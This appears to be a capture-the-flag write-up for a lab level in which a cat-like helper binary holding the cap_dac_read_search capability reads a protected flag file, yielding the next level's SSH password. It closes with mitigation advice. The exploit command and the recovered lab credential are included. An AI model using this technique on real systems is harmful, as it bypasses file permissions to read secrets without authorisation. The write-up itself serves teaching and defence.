# bonus02 — Linux file capability `cap_dac_read_search` on a `cat`-like helper

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/bonus02/mafia` — `-rwxr-x--- flagbonus02:bonus02_grp` (mode `0750`, **not** setuid) |
| **The catch** | `mafia` carries the file capability **`cap_dac_read_search=ep`** |
| **Class** | Over-privileged capability on a tool that reads an attacker-chosen path |
| **Executed as** | `bonus02` (euid never changes) — but DAC read checks are bypassed by the capability |
| **Credential recovered** | `cfiioecfib9aobid1abfa0ci8` (password for `bonus03`) |

The bonus02 README hint is:

```
The Mafia keeps its books in order. Always.
```

"Keeps its books … Always" = it can **always read the books** — any file,
regardless of who owns it. That is exactly what `cap_dac_read_search` grants.

## 2. Recon

```
$ cat ~/README
The Mafia keeps its books in order. Always.

$ id
uid=3002(bonus02) gid=3002(bonus02) groups=3002(bonus02),1001(levelgroup),4009(bonus02_grp)

$ ls -la /opt/snowcrash/bonus02/
-rwxr-x--- 1 flagbonus02 bonus02_grp 16328 Jun  9  2026 mafia

$ /opt/snowcrash/bonus02/mafia
usage: /opt/snowcrash/bonus02/mafia <document-path>
```

`mafia` is owned by `flagbonus02` and group `bonus02_grp`; `bonus02` is in that
group, so it is executable. It is **not setuid** (`0750`, no `s` bit), so by
file permissions alone running it should give no privilege.

There is **no** `mafia.service`, no cron, no timer, no path/socket unit, no
sudo rule and no daemon running as `flagbonus02` — the binary is only ever run
by hand. (Published write-ups that start it from a `mafia.service` processing a
spool directory do **not** match this VM generation.)

## 3. What the binary is

Carved from the VM disk image host-side (same technique as bonus01) and
disassembled:

```
$ file mafia
ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped

$ objdump -T mafia        # imported libc symbols — the whole set:
open  read  write  close  __fprintf_chk  strerror  __errno_location
```

`main(argc, argv)` in pseudo-C:

```c
if (argc != 2) { fprintf(stderr, "usage: %s <document-path>\n", argv[0]); return 1; }
int fd = open(argv[1], O_RDONLY);                 // no O_NOFOLLOW, no stat/access
if (fd < 0) { perror...; return 1; }
char buf[4096];
ssize_t n;
while ((n = read(fd, buf, 4096)) > 0) write(1, buf, n);
close(fd);
```

It is a plain `cat`: open the path, copy it to stdout. No privilege change, no
exec, no parsing. On its own, pointless — **unless** it can read files its
caller cannot. That is the capability.

## 4. The bug — an over-broad file capability

```
$ getcap /opt/snowcrash/bonus02/mafia
/opt/snowcrash/bonus02/mafia cap_dac_read_search=ep
```

`cap_dac_read_search` makes the kernel **skip the DAC read permission check**
(and directory search/execute check) for the process — see `capabilities(7)`.
The `ep` flags mean the capability is **e**ffective and **p**ermitted from the
moment the file is executed, even though euid stays `3002(bonus02)`.

So `mafia`, launched by us, reads *any* file on the system — including
`/home/flagbonus02/.flag`, which lives in a `0750 flagbonus02` directory we
cannot even `cd` into. No setuid, no race, no exploit code: the tool was simply
given a power far beyond its job of printing a document.

## 5. Exploit

```bash
/opt/snowcrash/bonus02/mafia /home/flagbonus02/.flag
```

## 6. Proof of execution

```
$ ls -ld /home/flagbonus02            # we cannot enter the directory
drwxr-x--- 2 flagbonus02 flagbonus02 4096 Jun  9  2026 /home/flagbonus02
$ cat /home/flagbonus02/.flag
cat: /home/flagbonus02/.flag: Permission denied

$ /opt/snowcrash/bonus02/mafia /home/flagbonus02/.flag
cfiioecfib9aobid1abfa0ci8

$ ssh -p 4242 bonus03@127.0.0.1         # password = cfiioecfib9aobid1abfa0ci8
bonus03@snowcrash:~$ id
uid=3003(bonus03) gid=3003(bonus03) groups=3003(bonus03),1001(levelgroup),4010(cic_grp)
```

`cat` is denied by DAC; `mafia` succeeds because the capability bypasses that
check. The recovered string is the `bonus03` SSH password.

## 7. Root cause and mitigation

- **Root cause:** `cap_dac_read_search` was attached to a general-purpose
  file-reader. Capabilities are not scoped to a target path, so "read the one
  book it is supposed to read" became "read every file on the host, as any
  unprivileged caller."
- **Mitigation:** do not grant `cap_dac_*` to tools that open caller-controlled
  paths. If a service must read one protected file, make the helper setuid to a
  dedicated account and have it open a single hard-coded path with
  `O_NOFOLLOW`, or keep the data in a group the legitimate reader belongs to.
  Audit the whole filesystem with `getcap -r /` and remove stray capabilities.
